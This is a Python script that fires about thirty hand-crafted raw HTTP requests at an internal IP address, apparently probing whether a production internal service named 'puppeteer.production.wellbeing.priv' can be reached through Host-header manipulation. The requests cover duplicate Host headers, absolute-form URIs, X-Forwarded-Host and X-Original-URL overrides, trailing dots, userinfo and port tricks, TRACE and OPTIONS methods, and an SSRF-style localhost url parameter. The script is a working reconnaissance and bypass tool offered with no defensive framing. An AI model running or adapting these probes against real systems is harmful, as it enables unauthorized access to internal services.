import socket, re

IP = '10.32.193.117'
DEFAULT_HINT = b'thirdparty internal service'
PP = 'puppeteer.production.wellbeing.priv'

def raw(req, timeout=4.0, maxb=4000):
    try:
        s = socket.create_connection((IP, 80), timeout)
        s.settimeout(timeout)
        s.sendall(req if isinstance(req, bytes) else req.encode())
        d = b''
        while len(d) < maxb:
            try:
                c = s.recv(8192)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        return d
    except Exception as e:
        return b'ERR ' + repr(e).encode()[:120]

def brief(d):
    if d.startswith(b'ERR'):
        return d.decode('latin1')[:120]
    m = re.match(rb'HTTP/\S+\s+(\d+)', d)
    code = m.group(1).decode() if m else '??'
    b = d.split(b'\r\n\r\n', 1)[-1]
    if DEFAULT_HINT in b:
        return code + ' DEFAULT404'
    return '%s len=%d %r' % (code, len(b), b[:140])

def req(hostline, path='/', method='GET', extra=''):
    return '%s %s HTTP/1.1\r\n%s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: close\r\n%s\r\n' % (method, path, hostline, extra)

tests = []
tests.append(('absform_pp_hostx', 'GET http://%s/ HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n' % PP))
tests.append(('absform_pp_hostip', 'GET http://%s/ HTTP/1.1\r\nHost: 10.32.193.117\r\nConnection: close\r\n\r\n' % PP))
tests.append(('absform_x_hostpp', 'GET http://x/ HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n' % PP))
tests.append(('http10_nohost', 'GET / HTTP/1.0\r\n\r\n'))
tests.append(('http10_hostpp', 'GET / HTTP/1.0\r\nHost: %s\r\n\r\n' % PP))
tests.append(('dup_host_x_then_pp', 'GET / HTTP/1.1\r\nHost: x\r\nHost: %s\r\nConnection: close\r\n\r\n' % PP))
tests.append(('dup_host_pp_then_x', 'GET / HTTP/1.1\r\nHost: %s\r\nHost: x\r\nConnection: close\r\n\r\n' % PP))
tests.append(('xfh_pp', req('Host: x', extra='X-Forwarded-Host: %s\r\n' % PP)))
tests.append(('xfh_pp_only', 'GET / HTTP/1.1\r\nX-Forwarded-Host: %s\r\nConnection: close\r\n\r\n' % PP))
tests.append(('xorig_pp', req('Host: x', extra='X-Original-Host: %s\r\nX-Original-URL: /\r\nX-Rewrite-URL: /\r\n' % PP)))
tests.append(('xhost_pp', req('Host: x', extra='X-Host: %s\r\nX-Backend-Host: %s\r\nX-Forwarded-Server: %s\r\n' % (PP, PP, PP))))
tests.append(('pp_trailingdot', req('Host: %s.' % PP)))
tests.append(('pp_upper', req('Host: %s' % PP.upper())))
tests.append(('pp_port80', req('Host: %s:80' % PP)))
tests.append(('pp_port3000', req('Host: %s:3000' % PP)))
tests.append(('pp_userinfo', req('Host: x@%s' % PP)))
tests.append(('pp_comma', req('Host: x,%s' % PP)))
tests.append(('pp_space', req('Host:  %s ' % PP)))
tests.append(('pp_tab', req('Host:\t%s' % PP)))
tests.append(('pp_double_dot', req('Host: %s..' % PP)))
tests.append(('pp_suffix_junk', req('Host: %s.evil' % PP)))
tests.append(('trace_pp', req('Host: %s' % PP, method='TRACE')))
tests.append(('options_pp', req('Host: %s' % PP, method='OPTIONS')))
tests.append(('head_pp', req('Host: %s' % PP, method='HEAD')))
tests.append(('pp_health', req('Host: %s' % PP, path='/health')))
tests.append(('pp_metrics', req('Host: %s' % PP, path='/metrics')))
tests.append(('pp_robots', req('Host: %s' % PP, path='/robots.txt')))
tests.append(('pp_api', req('Host: %s' % PP, path='/api')))
tests.append(('pp_url_q', req('Host: %s' % PP, path='/?url=http://127.0.0.1:3000/')))
tests.append(('xhost_pp_hostpp', req('Host: %s' % PP, extra='X-Forwarded-Host: x\r\n')))

for name, r in tests:
    d = raw(r)
    print('T', name, brief(d))
print('DONE')
